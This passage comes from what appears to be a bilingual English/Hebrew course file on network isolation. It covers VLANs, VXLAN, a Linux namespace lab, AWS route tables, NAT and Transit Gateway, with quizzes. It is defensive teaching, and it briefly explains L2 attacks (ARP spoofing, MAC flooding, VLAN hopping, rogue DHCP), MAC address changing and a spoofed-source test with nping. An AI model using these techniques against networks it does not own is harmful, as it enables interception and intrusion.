<li><strong>Trunk port</strong>: נושא הרבה VLANs, ה-frames עם תג (בין switches, או בין switch ל-hypervisor).</li>
</ul>
<p><strong>Private VLANs</strong> (RFC 5517) מבודדים מכונות <em>בתוך</em> VLAN אחד ו-subnet אחד. Port יכול להיות <em>promiscuous</em> (ה-gateway, מדבר עם כולם), <em>isolated</em> (מדבר רק עם promiscuous) או <em>community</em> (מדבר עם הקהילה שלו ועם promiscuous). ספקי hosting משתמשים בזה כדי ש-200 שרתים של לקוחות שונים יחלקו /24 אחד בלי לראות זה את זה.</p>
<p>התקפות L2 קלאסיות וההגנות שלהן ב-switch:</p>
<table>
<tr><th>התקפה</th><th>איך</th><th>הגנה</th></tr>
<tr><td>ARP spoofing</td><td>שולחים תשובות מזויפות "10.0.1.1 is-at &lt;my MAC&gt;" כדי להפוך ל-man-in-the-middle</td><td>Dynamic ARP Inspection יחד עם DHCP snooping</td></tr>
<tr><td>MAC flooding</td><td>ממלאים את טבלת ה-CAM של ה-switch כדי שיציף כל frame כמו hub</td><td>port security: מקסימום N כתובות MAC ל-port</td></tr>
<tr><td>VLAN hopping (תג כפול)</td><td>שולחים frames עם שני תגי 802.1Q על ה-native VLAN</td><td>לא לשים מכונות על VLAN 1 או על ה-native VLAN, ולתייג גם אותו</td></tr>
<tr><td>Rogue DHCP</td><td>מחלקים את עצמך בתור default gateway</td><td>DHCP snooping (רק ports מהימנים)</td></tr>
</table>
<blockquote>⚠️ סינון MAC לבד הוא לא בקרת אבטחה: משנים כתובת MAC בקלות עם <code>ip link set dev eth0 address ...</code>. תשתמש בו רק יחד עם אימות ports ב-802.1X.</blockquote>`
        )
      },
      {
        h: T("L2 in the cloud and in Kubernetes: VXLAN and the missing broadcast", "L2 בענן וב-Kubernetes: VXLAN וה-broadcast שנעלם"),
        body: T(
          `<p>Public clouds don't give you a real L2 segment. In an AWS VPC the hypervisor (Nitro) answers ARP itself, broadcast and multicast are not forwarded, and every packet is checked against the ENI it came from (the <strong>source/destination check</strong>). So ARP spoofing another tenant, or even another instance in your own subnet, simply doesn't work. Azure and GCP behave similarly. The isolation you configure starts at L3.</p>
<p>Under the hood clouds and container networks use <strong>overlays</strong>: the original L2 frame is wrapped in UDP and sent over the L3 underlay. <strong>VXLAN</strong> (RFC 7348) has a 24-bit VNI, so about <strong>16 million</strong> segments instead of 4,094 VLANs.</p>
<pre>outer IP (node A -&gt; node B) | UDP dport 4789 | VXLAN hdr (VNI 42) | inner Ethernet | inner IP (pod -&gt; pod)
overhead: ~50 bytes  -&gt;  pod MTU 1450 on a 1500 underlay</pre>
<p>In Kubernetes, Flannel and Cilium (in tunnel mode) use VXLAN between nodes (Linux default port 8472 for both), Calico can use VXLAN (4789) or IP-in-IP, and Cilium also supports Geneve (6081). An overlay <strong>is not a security boundary by itself</strong>: every Pod is in one big flat network unless NetworkPolicy (step 4) says otherwise, and VXLAN packets are not encrypted. If you need encryption between nodes, turn on WireGuard or IPsec in the CNI.</p>
<blockquote>⚠️ Production tip: a classic silent failure: the overlay port (UDP 8472 or 4789) is blocked between node security groups after someone "tightens" them. Pods on the same node work, pods on different nodes time out. Always allow the overlay port between nodes, and only between nodes.</blockquote>`,
          `<p>עננים ציבוריים לא נותנים לך סגמנט L2 אמיתי. ב-VPC של AWS ה-hypervisor (Nitro) עונה על ARP בעצמו, broadcast ו-multicast לא מועברים, וכל packet נבדק מול ה-ENI שממנו הוא יצא (ה-<strong>source/destination check</strong>). לכן ARP spoofing ל-tenant אחר, או אפילו ל-instance אחר ב-subnet שלך, פשוט לא עובד. Azure ו-GCP מתנהגים דומה. הבידוד שאתה מגדיר מתחיל ב-L3.</p>
<p>מתחת למכסה המנוע, עננים ורשתות קונטיינרים משתמשים ב-<strong>overlays</strong>: ה-frame המקורי של L2 נעטף ב-UDP ונשלח מעל רשת ה-underlay של L3. ל-<strong>VXLAN</strong> (RFC 7348) יש VNI של 24 bits, כלומר בערך <strong>16 מיליון</strong> סגמנטים במקום 4,094 VLANs.</p>
<pre>outer IP (node A -&gt; node B) | UDP dport 4789 | VXLAN hdr (VNI 42) | inner Ethernet | inner IP (pod -&gt; pod)
overhead: ~50 bytes  -&gt;  pod MTU 1450 on a 1500 underlay</pre>
<p>ב-Kubernetes, Flannel ו-Cilium (במצב tunnel) משתמשים ב-VXLAN בין nodes (ה-port שמוגדר כברירת מחדל ב-Linux הוא 8472 לשניהם), Calico יכול להשתמש ב-VXLAN (4789) או ב-IP-in-IP, ו-Cilium תומך גם ב-Geneve (6081). Overlay <strong>הוא לא גבול אבטחה בפני עצמו</strong>: כל ה-Pod-ים נמצאים ברשת שטוחה אחת גדולה, אלא אם NetworkPolicy (שלב 4) אומרת אחרת, ו-packets של VXLAN לא מוצפנים. אם צריך הצפנה בין nodes, מדליקים WireGuard או IPsec ב-CNI.</p>
<blockquote>⚠️ טיפ לפרודקשן: תקלה שקטה קלאסית: ה-port של ה-overlay (UDP 8472 או 4789) נחסם בין ה-security groups של ה-nodes אחרי שמישהו "הידק" אותם. Pod-ים על אותו node עובדים, Pod-ים על nodes שונים מקבלים timeout. תמיד לאפשר את ה-port של ה-overlay בין nodes, ורק בין nodes.</blockquote>`
        )
      },
      {
        h: T("Prove it: two VLANs on one Linux bridge", "להוכיח שזה עובד: שני VLANs על bridge אחד ב-Linux"),
        body: T(
          `<p>You can build a VLAN-aware switch on any Linux box (root, a throwaway VM) with network namespaces. Three "hosts" in the <strong>same subnet</strong>, a and b in VLAN 10, c in VLAN 20:</p>
<pre>ip link add br0 type bridge vlan_filtering 1 &amp;&amp; ip link set br0 up
for n in a b c; do
  ip netns add $n
  ip link add veth-$n type veth peer name eth0 netns $n
  ip link set veth-$n master br0 up
  ip -n $n link set eth0 up
done
ip -n a addr add 10.0.0.1/24 dev eth0
ip -n b addr add 10.0.0.2/24 dev eth0
ip -n c addr add 10.0.0.3/24 dev eth0
for p in a:10 b:10 c:20; do
  n=\${p%:*}; v=\${p#*:}
  bridge vlan del dev veth-$n vid 1
  bridge vlan add dev veth-$n vid $v pvid untagged
done</pre>
<p>Now the test. Same subnet, same bridge, different VLAN:</p>
<pre>$ ip netns exec a ping -c1 -W1 10.0.0.2     # MUST SUCCEED (same VLAN)
1 packets transmitted, 1 received, 0% packet loss

$ ip netns exec a ping -c1 -W1 10.0.0.3     # MUST FAIL (VLAN 20)
From 10.0.0.1 icmp_seq=1 Destination Host Unreachable
1 packets transmitted, 0 received, +1 errors, 100% packet loss

$ ip netns exec a ip neigh                  # the ARP for .3 never got an answer
10.0.0.3 dev eth0 FAILED
10.0.0.2 dev eth0 lladdr 6a:... REACHABLE</pre>
<p><code>FAILED</code> in the ARP table is the L2 signature: the broadcast never reached c. Clean up with <code>ip netns del a; ip netns del b; ip netns del c; ip link del br0</code>.</p>
<p>In a cloud VPC, the equivalent proof is that a spoofed packet goes nowhere: send from an instance with a source IP that isn't its own (e.g. with <code>nping --source-ip</code>) and capture on the target; nothing arrives, because the source/destination check drops it.</p>`,
          `<p>אפשר לבנות switch שמכיר VLANs על כל מכונת Linux (root, VM חד-פעמי) בעזרת network namespaces. שלוש "מכונות" ב-<strong>אותו subnet</strong>, כש-a ו-b ב-VLAN 10 ו-c ב-VLAN 20:</p>
<pre>ip link add br0 type bridge vlan_filtering 1 &amp;&amp; ip link set br0 up
for n in a b c; do
  ip netns add $n
  ip link add veth-$n type veth peer name eth0 netns $n
  ip link set veth-$n master br0 up
  ip -n $n link set eth0 up
done
ip -n a addr add 10.0.0.1/24 dev eth0
ip -n b addr add 10.0.0.2/24 dev eth0
ip -n c addr add 10.0.0.3/24 dev eth0
for p in a:10 b:10 c:20; do
  n=\${p%:*}; v=\${p#*:}
  bridge vlan del dev veth-$n vid 1
  bridge vlan add dev veth-$n vid $v pvid untagged
done</pre>
<p>ועכשיו הבדיקה. אותו subnet, אותו bridge, VLAN שונה:</p>
<pre>$ ip netns exec a ping -c1 -W1 10.0.0.2     # MUST SUCCEED (same VLAN)
1 packets transmitted, 1 received, 0% packet loss

$ ip netns exec a ping -c1 -W1 10.0.0.3     # MUST FAIL (VLAN 20)
From 10.0.0.1 icmp_seq=1 Destination Host Unreachable
1 packets transmitted, 0 received, +1 errors, 100% packet loss

$ ip netns exec a ip neigh                  # the ARP for .3 never got an answer
10.0.0.3 dev eth0 FAILED
10.0.0.2 dev eth0 lladdr 6a:... REACHABLE</pre>
<p><code>FAILED</code> בטבלת ה-ARP הוא החתימה של L2: ה-broadcast אף פעם לא הגיע ל-c. מנקים עם <code>ip netns del a; ip netns del b; ip netns del c; ip link del br0</code>.</p>
<p>ב-VPC בענן, ההוכחה המקבילה היא ש-packet מזויף לא מגיע לשום מקום: שולחים מ-instance עם source IP שהוא לא שלו (למשל עם <code>nping --source-ip</code>) ומסניפים על היעד. שום דבר לא מגיע, כי ה-source/destination check זורק אותו.</p>`
        )
      }
    ],
    diagram: `  one Linux bridge (vlan_filtering=1)
  +--------------------------------------------+
  |  veth-a [pvid 10]  veth-b [pvid 10]  veth-c [pvid 20]
  +-----|------------------|------------------|-+
     ns a 10.0.0.1      ns b 10.0.0.2      ns c 10.0.0.3
        |<---- ARP ok ---->|                  |
        |------- ARP broadcast never crosses -X|
  cloud: node A --[UDP 8472/4789 VXLAN, VNI]--> node B  (overlay, not encryption)`,
    handsOn: [
      { cmd: "ip -d link show | grep -E 'vlan|vxlan' ; bridge vlan show", what: T("Show VLAN and VXLAN interfaces with their IDs, and which VLANs each bridge port carries.", "להציג ממשקי VLAN ו-VXLAN עם ה-IDs שלהם, ואילו VLANs כל port ב-bridge נושא.") },
      { cmd: "sudo tcpdump -ni eth0 arp or 'udp port 8472 or udp port 4789'", what: T("Watch ARP broadcasts and overlay (VXLAN) traffic on a node. On a Kubernetes node you'll see pod-to-pod traffic wrapped in UDP.", "לראות ARP broadcasts ותעבורת overlay (VXLAN) על node. על node של Kubernetes תראה תעבורת Pod ל-Pod עטופה ב-UDP.") },
      { cmd: "aws ec2 describe-instances --instance-ids i-0abc --query 'Reservations[].Instances[].SourceDestCheck'", what: T("Check the source/destination check. It should be true for everything except NAT instances and virtual appliances that really forward traffic.", "לבדוק את ה-source/destination check. הוא צריך להיות true לכל דבר חוץ מ-NAT instances ו-appliances וירטואליים שבאמת מעבירים תעבורה.") },
      { cmd: "ip netns exec a ping -c1 -W1 10.0.0.3", what: T("The lab test from the last section: must fail across VLANs even inside the same /24.", "בדיקת המעבדה מהפרק האחרון: חייבת להיכשל בין VLANs, גם בתוך אותו /24.") }
    ],
    mnemonic: T(
      "\"Same broadcast, same trust\". VLAN = glass walls in one office (4,094), VXLAN = the same walls shipped in UDP envelopes (16M), private VLAN = everyone in a booth, talking only to the door.",
      "\"אותו broadcast, אותו אמון\". VLAN = קירות זכוכית במשרד אחד (4,094), VXLAN = אותם קירות שנשלחים במעטפות UDP (16 מיליון), private VLAN = כל אחד בתא, ומדבר רק עם הדלת."
    ),
    pitfalls: [
      T("Treating the VXLAN overlay in Kubernetes as isolation. It connects every Pod to every Pod; isolation is NetworkPolicy's job.", "להתייחס ל-overlay של VXLAN ב-Kubernetes כאל בידוד. הוא מחבר כל Pod לכל Pod; בידוד זה התפקיד של NetworkPolicy."),
      T("Blocking the overlay UDP port between nodes while tightening SGs: cross-node pod traffic dies, same-node traffic still works, and debugging takes hours.", "לחסום את ה-port של ה-UDP של ה-overlay בין nodes בזמן הידוק SGs: תעבורת Pod-ים בין nodes מתה, תעבורה באותו node עדיין עובדת, והדיבאג לוקח שעות."),
      T("Relying on MAC filtering or 'hidden' VLANs. MACs are spoofable and VLAN hopping exists; control traffic at L3/L4 between VLANs.", "לסמוך על סינון MAC או על VLANs 'נסתרים'. אפשר לזייף MAC ו-VLAN hopping קיים; שולטים בתעבורה ב-L3/L4 בין ה-VLANs."),
      T("Disabling the source/destination check on ordinary instances 'to make routing work'. It re-enables spoofed traffic from that ENI.", "לכבות את ה-source/destination check על instances רגילים 'כדי שה-routing יעבוד'. זה מחזיר את האפשרות לשלוח תעבורה מזויפת מה-ENI הזה.")
    ],
    interview: [
      {
        q: T("Why can't you ARP-spoof in an AWS VPC, and what does that mean for your isolation design?", "למה אי אפשר לעשות ARP spoofing ב-VPC של AWS, ומה זה אומר לתכנון הבידוד שלך?"),
        a: T("The VPC isn't a real L2 network: the hypervisor answers ARP, broadcast isn't forwarded, and the source/destination check drops packets whose addresses don't belong to the ENI. So L2 attacks between instances don't work, and your isolation design starts at L3 (subnets, routes) and L4 (security groups).", "ה-VPC הוא לא רשת L2 אמיתית: ה-hypervisor עונה על ARP, broadcast לא מועבר, וה-source/destination check זורק packets שהכתובות שלהם לא שייכות ל-ENI. לכן התקפות L2 בין instances לא עובדות, ותכנון הבידוד מתחיל ב-L3 (subnets, routes) וב-L4 (security groups).")
      },
      {
        q: T("VLAN vs VXLAN: when do you meet each?", "VLAN מול VXLAN: איפה פוגשים כל אחד?"),
        a: T("VLANs (802.1Q, 12-bit ID, up to 4,094) segment physical switches on-prem and in data centers. VXLAN (24-bit VNI, about 16M segments) tunnels L2 frames over UDP across an L3 network: cloud providers, data center fabrics with EVPN, and Kubernetes CNIs between nodes. Neither encrypts; both are segmentation, not authorization.", "VLANs (802.1Q, ID של 12 bits, עד 4,094) מחלקים switches פיזיים ב-on-prem ובדאטה סנטרים. VXLAN (VNI של 24 bits, בערך 16 מיליון סגמנטים) מעביר frames של L2 בתוך UDP מעל רשת L3: ספקי ענן, fabrics של דאטה סנטר עם EVPN, ו-CNIs של Kubernetes בין nodes. אף אחד מהם לא מצפין; שניהם segmentation, לא authorization.")
      }
    ],
    quiz: [
      {
        q: T("Two hosts are in the same /24 but on different VLANs on the same switch. Ping between them...", "שתי מכונות באותו /24 אבל ב-VLANs שונים על אותו switch. Ping ביניהן..."),
        options: [T("Works, same subnet", "עובד, אותו subnet"), T("Fails: ARP broadcasts don't cross VLANs, so neither learns the other's MAC", "נכשל: ARP broadcasts לא חוצים VLANs, אז אף אחד לא לומד את ה-MAC של השני"), T("Works but slowly", "עובד, אבל לאט"), T("Works only for TCP", "עובד רק ל-TCP")],
        answer: 1,
        explain: T("Different VLAN means different broadcast domain. Without a router between them, ARP fails and you see 'Destination Host Unreachable'.", "VLAN שונה אומר broadcast domain שונה. בלי router ביניהן, ה-ARP נכשל ורואים 'Destination Host Unreachable'.")
      },
      {
        q: T("After tightening node security groups, pods on the same node talk fine but pods on different nodes time out (Flannel VXLAN). Most likely cause?", "אחרי הידוק ה-security groups של ה-nodes, Pod-ים על אותו node מדברים בסדר אבל Pod-ים על nodes שונים מקבלים timeout (Flannel עם VXLAN). מה הסיבה הסבירה?"),
        options: [T("CoreDNS is down", "CoreDNS למטה"), T("UDP 8472 between nodes is now blocked", "UDP 8472 בין ה-nodes חסום עכשיו"), T("The pods ran out of memory", "ל-Pod-ים נגמר הזיכרון"), T("A NetworkPolicy was deleted", "NetworkPolicy נמחקה")],
        answer: 1,
        explain: T("Cross-node pod traffic is encapsulated in VXLAN over UDP 8472 (Linux default, used by Flannel). Same-node traffic never leaves the node, so it keeps working.", "תעבורת Pod-ים בין nodes עטופה ב-VXLAN מעל UDP 8472 (ברירת המחדל ב-Linux, ו-Flannel משתמש בה). תעבורה באותו node לא יוצאת ממנו, אז היא ממשיכה לעבוד.")
      },
      {
        q: T("Which switch feature stops a host from claiming to be the default gateway via fake ARP replies?", "איזו יכולת של switch מונעת ממכונה להתחזות ל-default gateway עם תשובות ARP מזויפות?"),
        options: [T("Spanning Tree", "Spanning Tree"), T("Dynamic ARP Inspection (with DHCP snooping)", "Dynamic ARP Inspection (יחד עם DHCP snooping)"), T("Jumbo frames", "Jumbo frames"), T("LACP", "LACP")],
        answer: 1,
        explain: T("DAI validates ARP packets against the DHCP snooping binding table (IP-MAC-port) and drops forged ones.", "DAI בודק packets של ARP מול טבלת ה-bindings של DHCP snooping (IP, MAC ו-port) וזורק את המזויפים.")
      }
    ],
    related: ["iso-0-map", "iso-2-l3-subnets-routing", "k8s-networking-cni", "linux-namespaces-hands-on", "net-osi-tcpip"]
  });

  // ------------------------------------------------------------------ iso-2: L3
  INFRA.lessons.push({
    id: "iso-2-l3-subnets-routing",
    track: "networking",
    order: 142,
    icon: "🛣️",
    level: 2,
    minutes: 14,
    title: T("Isolation step 2: L3 (VPCs, subnets, route tables, NAT, peering)", "בידוד שלב 2: L3 (VPC-ים, subnets, route tables, NAT, peering)"),
    tldr: T(
      "At L3 the strongest rule is the simplest: no route, no reach. A subnet is 'public' or 'private' only because of its route table; data subnets get no route to the internet at all; peering is non-transitive and requires non-overlapping CIDRs; a Transit Gateway with separate route tables lets you decide which VPCs may see each other.",
      "ב-L3 הכלל הכי חזק הוא גם הכי פשוט: אין route, אין גישה. Subnet הוא 'ציבורי' או 'פרטי' רק בגלל ה-route table שלו; subnets של data לא מקבלים route לאינטרנט בכלל; peering הוא לא טרנזיטיבי ודורש CIDRs שלא חופפים; ו-Transit Gateway עם route tables נפרדות מאפשר לך להחליט אילו VPC-ים רואים זה את זה."
    ),
    analogy: T(
      "Routes are roads. A firewall is a guard at a door, but if no road leads to the building, no guard is needed, and a guard who falls asleep doesn't matter. Peering is a private bridge between two neighborhoods (and you can't cross two bridges in a row). A Transit Gateway is a highway interchange where you choose which exits each neighborhood gets.",
      "Routes הם כבישים. Firewall הוא שומר בדלת, אבל אם אין כביש שמגיע לבניין, לא צריך שומר, ושומר שנרדם לא משנה כלום. Peering הוא גשר פרטי בין שתי שכונות (ואי אפשר לחצות שני גשרים ברצף). Transit Gateway הוא מחלף שבו אתה בוחר לאילו יציאות כל שכונה מקבלת גישה."
    ),
    sections: [
      {
        h: T("No route = no reach", "אין route = אין גישה"),
        body: T(
          `<p>A packet can only arrive if every hop has a route toward the destination <em>and</em> the reply has a route back. Routes are enforced by the cloud fabric, outside your VMs, so nothing an attacker does inside an instance can add a path the route table doesn't have. That makes routing the most robust isolation tool you have, and the most under-used.</p>
<p>A VPC route table, in plain words:</p>
<pre>$ aws ec2 describe-route-tables --route-table-ids rtb-0data \\
    --query 'RouteTables[].Routes[].[DestinationCidrBlock,GatewayId,NatGatewayId,State]' --output text
10.20.0.0/16   local    None   active
# that's it: no 0.0.0.0/0. The data subnet can talk inside the VPC and nowhere else.

$ aws ec2 describe-route-tables --route-table-ids rtb-0app ...
10.20.0.0/16   local    None              active
0.0.0.0/0      None     nat-0a1b2c3d4e    active   # out via NAT, never in
pl-63a5400a    vpce-0s3gw          None   active   # S3 through a gateway endpoint (step 5)</pre>
<p>The <code>local</code> route can't be removed: <strong>every subnet in a VPC can route to every other subnet in it</strong>. So inside one VPC, L3 separates you from the outside world, not from each other. Separation between tiers inside a VPC is L4's job (step 3); separation between environments is a separate VPC (and ideally a separate account).</p>`,
          `<p>Packet יכול להגיע רק אם בכל hop יש route לכיוון היעד, <em>וגם</em> לתשובה יש route חזרה. Routes נאכפים על ידי ה-fabric של הענן, מחוץ ל-VMs שלך, כך ששום דבר שתוקף עושה בתוך instance לא יכול להוסיף מסלול שאין ב-route table. זה הופך את ה-routing לכלי הבידוד הכי עמיד שיש לך, וגם לזה שהכי פחות משתמשים בו.</p>
<p>Route table של VPC, במילים פשוטות:</p>
<pre>$ aws ec2 describe-route-tables --route-table-ids rtb-0data \\
    --query 'RouteTables[].Routes[].[DestinationCidrBlock,GatewayId,NatGatewayId,State]' --output text
10.20.0.0/16   local    None   active
# that's it: no 0.0.0.0/0. The data subnet can talk inside the VPC and nowhere else.

$ aws ec2 describe-route-tables --route-table-ids rtb-0app ...
10.20.0.0/16   local    None              active
0.0.0.0/0      None     nat-0a1b2c3d4e    active   # out via NAT, never in
pl-63a5400a    vpce-0s3gw          None   active   # S3 through a gateway endpoint (step 5)</pre>
<p>אי אפשר למחוק את ה-route של <code>local</code>: <strong>כל subnet ב-VPC יכול לנתב לכל subnet אחר באותו VPC</strong>. כלומר בתוך VPC אחד, L3 מפריד אותך מהעולם בחוץ, לא אחד מהשני. הפרדה בין שכבות בתוך ה-VPC היא העבודה של L4 (שלב 3); הפרדה בין סביבות היא VPC נפרד (ועדיף account נפרד).</p>`
        )
      },
      {
        h: T("Public, private and isolated subnets, and NAT", "Subnets ציבוריים, פרטיים ומבודדים, ו-NAT"),
        body: T(
          `<p>Three kinds of subnet, defined only by routes:</p>
<table>
<tr><th>Kind</th><th>Default route</th><th>Reachable from internet?</th><th>Put here</th></tr>
<tr><td>Public</td><td><code>0.0.0.0/0 -&gt; igw-</code></td><td>yes, if the resource has a public IP</td><td>load balancers, NAT gateways, nothing else</td></tr>
<tr><td>Private</td><td><code>0.0.0.0/0 -&gt; nat-</code></td><td>no, outbound only</td><td>app servers, Kubernetes nodes</td></tr>
<tr><td>Isolated</td><td>none</td><td>no, and no outbound either</td><td>databases, caches, internal-only services</td></tr>
</table>
<p><strong>NAT is one-way by design</strong>: private hosts start connections out, the NAT gateway rewrites the source to its own Elastic IP, and only replies to those connections come back. Nobody on the internet can open a connection to a host behind NAT. That's useful isolation, but NAT is <em>not</em> a firewall: it allows outbound to any destination on any port (step 7 fixes that), and it costs money (in AWS us-east-1 about $0.045 per hour plus $0.045 per GB processed).</p>
<pre>10.20.0.0/16    prod VPC
  10.20.0.0/22     public    a/b/c   ALB, NAT GW          rt: 0/0 -&gt; igw
  10.20.16.0/20    app       a/b/c   EKS nodes + pods      rt: 0/0 -&gt; nat (same AZ)
  10.20.64.0/22    data      a/b/c   RDS, ElastiCache      rt: local only</pre>
<blockquote>⚠️ Production tip: "Public" is a property of the route table, so a database launched in the wrong subnet with <code>PubliclyAccessible=true</code> gets an internet-routable address in minutes. Guard it twice: no data resources in public subnets (policy-as-code, step 8), and on Azure note that default outbound internet access for VMs is being retired, so new subnets should be private and use an explicit NAT Gateway or firewall.</blockquote>`,
          `<p>שלושה סוגי subnet, שמוגדרים רק לפי routes:</p>
<table>
<tr><th>סוג</th><th>Default route</th><th>נגיש מהאינטרנט?</th><th>מה שמים כאן</th></tr>
<tr><td>Public</td><td><code>0.0.0.0/0 -&gt; igw-</code></td><td>כן, אם למשאב יש IP ציבורי</td><td>load balancers ו-NAT gateways, ושום דבר אחר</td></tr>
<tr><td>Private</td><td><code>0.0.0.0/0 -&gt; nat-</code></td><td>לא, רק יציאה</td><td>שרתי אפליקציה, nodes של Kubernetes</td></tr>
<tr><td>Isolated</td><td>אין</td><td>לא, וגם אין יציאה</td><td>מסדי נתונים, caches, שירותים פנימיים בלבד</td></tr>
</table>
<p><strong>NAT הוא חד-כיווני מעצם התכנון</strong>: מכונות פרטיות פותחות חיבורים החוצה, ה-NAT gateway משכתב את ה-source ל-Elastic IP שלו, ורק תשובות לחיבורים האלה חוזרות. אף אחד באינטרנט לא יכול לפתוח חיבור למכונה שמאחורי NAT. זה בידוד שימושי, אבל NAT הוא <em>לא</em> firewall: הוא מאפשר יציאה לכל יעד ולכל port (שלב 7 מתקן את זה), והוא עולה כסף (ב-AWS ב-us-east-1 בערך $0.045 לשעה, ועוד $0.045 לכל GB שעובר).</p>
<pre>10.20.0.0/16    prod VPC
  10.20.0.0/22     public    a/b/c   ALB, NAT GW          rt: 0/0 -&gt; igw
  10.20.16.0/20    app       a/b/c   EKS nodes + pods      rt: 0/0 -&gt; nat (same AZ)
  10.20.64.0/22    data      a/b/c   RDS, ElastiCache      rt: local only</pre>
<blockquote>⚠️ טיפ לפרודקשן: "ציבורי" הוא תכונה של ה-route table, אז DB שעלה ב-subnet הלא נכון עם <code>PubliclyAccessible=true</code> מקבל כתובת שנגישה מהאינטרנט תוך דקות. שומרים על זה פעמיים: אין משאבי data ב-subnets ציבוריים (policy-as-code, שלב 8). וב-Azure שים לב שגישת האינטרנט היוצאת שניתנת כברירת מחדל ל-VMs נמצאת בתהליך הוצאה משימוש, אז subnets חדשים צריכים להיות פרטיים ולצאת דרך NAT Gateway או firewall מפורשים.</blockquote>`
        )
      },
      {
        h: T("Connecting VPCs on purpose: peering vs Transit Gateway", "לחבר VPC-ים בכוונה: peering מול Transit Gateway"),
        body: T(
          `<p>Eventually VPCs must talk: a shared-services VPC (CI runners, monitoring), a data platform, an on-prem link. How you connect them decides what is isolated from what.</p>
<ul>
<li><strong>VPC peering</strong>: a private link between exactly two VPCs. <strong>Non-transitive</strong>: if A peers with B and B peers with C, A still can't reach C through B. That's an isolation feature. The CIDRs must not overlap, and you still add routes on both sides for only the prefixes you want.</li>
<li><strong>Transit Gateway (AWS) / Virtual WAN hub (Azure) / NCC (GCP)</strong>: a regional router. Each attachment is associated with one TGW route table and propagates into chosen ones. With separate route tables you get segments: prod VPCs see shared-services, dev VPCs see shared-services, prod and dev never see each other.</li>
</ul>
<pre>TGW route table "prod"   : 10.20.0.0/16 (prod-a), 10.21.0.0/16 (prod-b), 10.0.0.0/20 (shared)
TGW route table "dev"    : 10.40.0.0/16 (dev),    10.0.0.0/20 (shared)
TGW route table "shared" : everything (shared must answer both)
# prod attachment associated with "prod", dev with "dev": no route prod &lt;-&gt; dev</pre>
<p><strong>Plan CIDRs so they never overlap</strong> across accounts, regions and on-prem (an IPAM such as AWS VPC IPAM helps). Overlap is not only an annoyance: it forces NAT hacks between networks, and the "quick fix" is often a big flat route like <code>10.0.0.0/8</code> that silently connects everything.</p>
<blockquote>💡 Real world: a common audit finding is a TGW with one default route table where every attachment associates and propagates. It's a flat network with extra steps: dev can reach prod RDS if the SGs happen to allow the VPC range. Splitting into segment route tables is usually a one-day change with a big blast-radius win.</blockquote>`,
          `<p>בסוף VPC-ים צריכים לדבר: VPC של shared services (CI runners, ניטור), פלטפורמת data, חיבור ל-on-prem. הדרך שבה מחברים אותם קובעת מה מבודד ממה.</p>
<ul>
<li><strong>VPC peering</strong>: קישור פרטי בין שני VPC-ים בדיוק. <strong>לא טרנזיטיבי</strong>: אם A מחובר ל-B ו-B מחובר ל-C, עדיין A לא מגיע ל-C דרך B. זו יכולת בידוד. ה-CIDRs לא יכולים לחפוף, ועדיין מוסיפים routes בשני הצדדים רק ל-prefixes שאתה רוצה.</li>
<li><strong>Transit Gateway (AWS), Virtual WAN hub (Azure), NCC (GCP)</strong>: router אזורי. כל attachment משויך ל-route table אחד של ה-TGW, ומפיץ את ה-routes שלו לטבלאות שבוחרים. עם route tables נפרדות מקבלים סגמנטים: VPC-ים של prod רואים את shared services, VPC-ים של dev רואים את shared services, ו-prod ו-dev אף פעם לא רואים זה את זה.</li>
</ul>
<pre>TGW route table "prod"   : 10.20.0.0/16 (prod-a), 10.21.0.0/16 (prod-b), 10.0.0.0/20 (shared)
TGW route table "dev"    : 10.40.0.0/16 (dev),    10.0.0.0/20 (shared)
TGW route table "shared" : everything (shared must answer both)
# prod attachment associated with "prod", dev with "dev": no route prod &lt;-&gt; dev</pre>
<p><strong>תתכנן CIDRs כך שאף פעם לא יחפפו</strong> בין accounts, regions ו-on-prem (IPAM כמו AWS VPC IPAM עוזר). חפיפה היא לא רק מטרד: היא מכריחה פתרונות NAT בין רשתות, ו"התיקון המהיר" הוא הרבה פעמים route שטוח וגדול כמו <code>10.0.0.0/8</code> שמחבר בשקט את הכול.</p>
<blockquote>💡 מהשטח: ממצא audit נפוץ הוא TGW עם route table ברירת מחדל אחת, שכל attachment משויך אליה ומפיץ אליה. זו רשת שטוחה עם צעדים נוספים: dev מגיע ל-RDS של prod אם ה-SGs במקרה מרשים את טווח ה-VPC. פיצול לטבלאות לפי סגמנט הוא בדרך כלל שינוי של יום אחד עם רווח גדול ב-blast radius.</blockquote>`
        )
      },
      {
        h: T("Prove it: routes that must not exist", "להוכיח שזה עובד: routes שאסור שיהיו"),
        body: T(
          `<p>L3 tests come in two kinds: <strong>config checks</strong> (read the route tables) and <strong>live probes</strong> (try to send a packet).</p>
<pre># 1. Config: no isolated (data) subnet may have a default route
$ aws ec2 describe-route-tables \\
    --filters Name=association.subnet-id,Values=subnet-0data1a \\
    --query "RouteTables[].Routes[?DestinationCidrBlock=='0.0.0.0/0']"
[ [] ]                                   # MUST be empty

# 2. Live, from a host in the data subnet: no way out
$ curl -sS -m 5 https://ifconfig.me
curl: (28) Connection timed out after 5001 milliseconds    # MUST FAIL

# 3. Live, from a host in the app subnet: out via NAT, with the NAT's IP
$ curl -sS -m 5 https://checkip.amazonaws.com
3.120.44.18                              # MUST SUCCEED and equal the NAT EIP

# 4. Live, from a dev VPC host: prod CIDR is unreachable
$ traceroute -n -T -p 5432 -w 2 10.20.64.10
 1  * * *
 2  * * *                                # MUST FAIL: no route, packets die at hop 1</pre>
<p>Then ask the cloud's analyzer to prove the negative with math instead of probes, for example AWS Reachability Analyzer from a dev ENI to the prod RDS ENI: the answer should be <code>NetworkPathFound: false</code> with an explanation like "no route to destination in the TGW route table". Step 8 shows the full commands.</p>`,
          `<p>בדיקות L3 הן משני סוגים: <strong>בדיקות קונפיגורציה</strong> (לקרוא את ה-route tables) ו<strong>בדיקות חיות</strong> (לנסות לשלוח packet).</p>
<pre># 1. Config: no isolated (data) subnet may have a default route
$ aws ec2 describe-route-tables \\
    --filters Name=association.subnet-id,Values=subnet-0data1a \\
    --query "RouteTables[].Routes[?DestinationCidrBlock=='0.0.0.0/0']"
[ [] ]                                   # MUST be empty

# 2. Live, from a host in the data subnet: no way out
$ curl -sS -m 5 https://ifconfig.me
curl: (28) Connection timed out after 5001 milliseconds    # MUST FAIL

# 3. Live, from a host in the app subnet: out via NAT, with the NAT's IP
$ curl -sS -m 5 https://checkip.amazonaws.com
3.120.44.18                              # MUST SUCCEED and equal the NAT EIP

# 4. Live, from a dev VPC host: prod CIDR is unreachable
$ traceroute -n -T -p 5432 -w 2 10.20.64.10
 1  * * *
 2  * * *                                # MUST FAIL: no route, packets die at hop 1</pre>
